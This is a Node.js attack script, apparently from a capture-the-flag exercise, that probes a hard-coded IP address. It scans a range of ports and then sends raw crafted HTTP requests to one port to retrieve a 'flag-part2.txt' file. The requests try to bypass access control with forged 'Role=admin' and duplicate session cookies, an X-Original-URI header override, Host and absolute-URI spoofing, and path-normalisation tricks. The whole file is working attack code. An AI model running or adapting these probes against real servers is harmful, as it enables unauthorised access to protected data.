import net from 'node:net';
import http from 'node:http';

const HOST = '110.42.47.164';

function httpGet(port, path = '/', timeout = 3000) {
  return new Promise((resolve) => {
    const req = http.request({ host: HOST, port, path, method: 'GET', timeout }, (res) => {
      let d = '';
      res.setEncoding('latin1');
      res.on('data', (c) => (d += c));
      res.on('end', () => resolve({ port, status: res.statusCode, headers: res.headers, body: d.slice(0, 200) }));
    });
    req.on('timeout', () => { req.destroy(); resolve({ port, status: 'timeout' }); });
    req.on('error', (e) => resolve({ port, status: 'err:' + e.code }));
    req.end();
  });
}

function raw(port, text, timeout = 3000) {
  return new Promise((resolve) => {
    const chunks = [];
    const s = new net.Socket();
    let done = false;
    const fin = (tag) => { if (done) return; done = true; try { s.destroy(); } catch {} resolve({ tag, data: Buffer.concat(chunks).toString('latin1') }); };
    s.setTimeout(timeout);
    s.on('timeout', () => fin('timeout'));
    s.on('error', (e) => { if (!chunks.length) fin('err:' + e.code); });
    s.on('data', (d) => chunks.push(d));
    s.on('close', () => fin('close'));
    s.connect(port, HOST, () => { s.write(text); setTimeout(() => fin('idle'), timeout - 400); });
  });
}

console.log('=== A) HTTP GET / on platform ports ===');
for (const p of [32040, 32050, 32060, 32065, 32070, 32072, 32073, 32074, 32075, 32080, 32090, 32100]) {
  const r = await httpGet(p, '/');
  const body = (r.body || '').replace(/\s+/g, ' ').slice(0, 90);
  const srv = r.headers ? (r.headers.server || r.headers['content-type'] || '') : '';
  console.log(`  ${p}  ${String(r.status).padEnd(10)} ${srv}  ${body}`);
}

console.log('\n=== B) HTTP GET /cos/... on neighbours of 32073 ===');
for (const p of [32072, 32073, 32074, 32075, 32080]) {
  const r = await httpGet(p, '/cos/blog-assets-1250000000/flag-part2.txt');
  console.log(`  ${p}  ${r.status}  ${(r.body || '').replace(/\s+/g, ' ').slice(0, 110)}`);
}

console.log('\n=== C) raw HTTP variants against 32073 ===');
const P = '/cos/blog-assets-1250000000/flag-part2.txt';
const variants = [
  ['HTTP/1.0 no Host', `GET ${P} HTTP/1.0\r\n\r\n`],
  ['HTTP/1.0 with Host', `GET ${P} HTTP/1.0\r\nHost: 110.42.47.164:32073\r\n\r\n`],
  ['absolute-URI', `GET http://110.42.47.164:32073${P} HTTP/1.1\r\nHost: 110.42.47.164:32073\r\nConnection: close\r\n\r\n`],
  ['absolute-URI otherhost', `GET http://localhost${P} HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n`],
  ['dup Cookie hdr', `GET ${P} HTTP/1.1\r\nHost: x\r\nCookie: sid=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\r\nCookie: sid=bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb\r\nConnection: close\r\n\r\n`],
  ['Cookie sid + Role', `GET ${P} HTTP/1.1\r\nHost: x\r\nCookie: sid=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa; Role=admin\r\nConnection: close\r\n\r\n`],
  ['Cookie with spaces', `GET ${P} HTTP/1.1\r\nHost: x\r\nCookie:   sid = aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa ;  role = admin\r\nConnection: close\r\n\r\n`],
  ['case SID cookie', `GET ${P} HTTP/1.1\r\nHost: x\r\nCookie: SID=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\r\nConnection: close\r\n\r\n`],
  ['X-Original-URI', `GET /nope HTTP/1.1\r\nHost: x\r\nX-Original-URI: ${P}\r\nConnection: close\r\n\r\n`],
  ['double slash start', `GET //cos/blog-assets-1250000000/flag-part2.txt HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n`],
  ['with query amp', `GET ${P}?& HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n`],
  ['trailing dot path', `GET ${P}. HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n`],
];
for (const [name, text] of variants) {
  const r = await raw(32073, text);
  const flat = (r.data || '').replace(/\r?\n/g, ' | ').slice(0, 200);
  console.log(`  ${name.padEnd(24)} ${r.tag.padEnd(8)} ${flat}`);
}
